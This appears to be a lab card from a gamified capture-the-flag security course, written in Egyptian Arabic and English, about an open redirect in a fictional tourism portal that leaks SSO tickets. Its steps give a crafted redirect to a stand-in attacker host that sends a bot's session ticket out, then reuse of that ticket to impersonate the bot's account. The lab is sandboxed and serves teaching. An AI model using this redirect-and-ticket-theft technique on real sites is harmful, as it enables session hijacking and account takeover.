# Vice City Tourism — Open Redirect (+ سرقة ticket بالبوت)

**المبنى:** كشك السياحة على Ocean Drive.
**النظام:** بوابة سياحية حقيقية — أماكن، فعاليات، شركاء فنادق/رحلات، وحساب "My trip".

لما تضغط "Visit partner" وانت داخل، الموقع بيحوّلك للشريك ومعاه `ticket` (SSO). المشكلة: `/go?next=` بيقبل أي دومين.

## رحلة الـ5 Keys
1. **استكشاف:** سجّل دخول (`visitor@example.vc / visit1986`) واضغط على شريك → لاحظ `/go?next=...`.
2. **فهم الآلية:** `next` بيقبل أي URL (مفيش allowlist).
3. **ملاحظة السلوك:** الـredirect بيضيف `ticket=<session>` للـURL الجديد — يعني الجلسة بتتسرّب لأي دومين.
4. **استغلال (Key 1 · flag):** جهّز `/go?next=http://attacker:8081/x` (الـattacker box بتاعتك — شوفها من `/attacker-console`) وابعتها لـ`/report` → وكيل السياحة (بوت) يفتحها وهو داخل → الـticket بتاعه يوصل لـattacker box → تقراه من `/attacker-console`. الـticket هو الـflag.
5. **إثبات الأثر (Key 2 · event):** استخدم الـticket: `/me?ticket=<ticket>` → بقيت وكيل السياحة.

## الأثر في اللعبة
إشعار. اللاب الجاي بقى متاح.

## ملاحظة عزل
البوت بيتبع الـredirects يدويًا وبس لـ{موقع السياحة, attacker box}. أي دومين تاني = blocked. مفيش إنترنت.
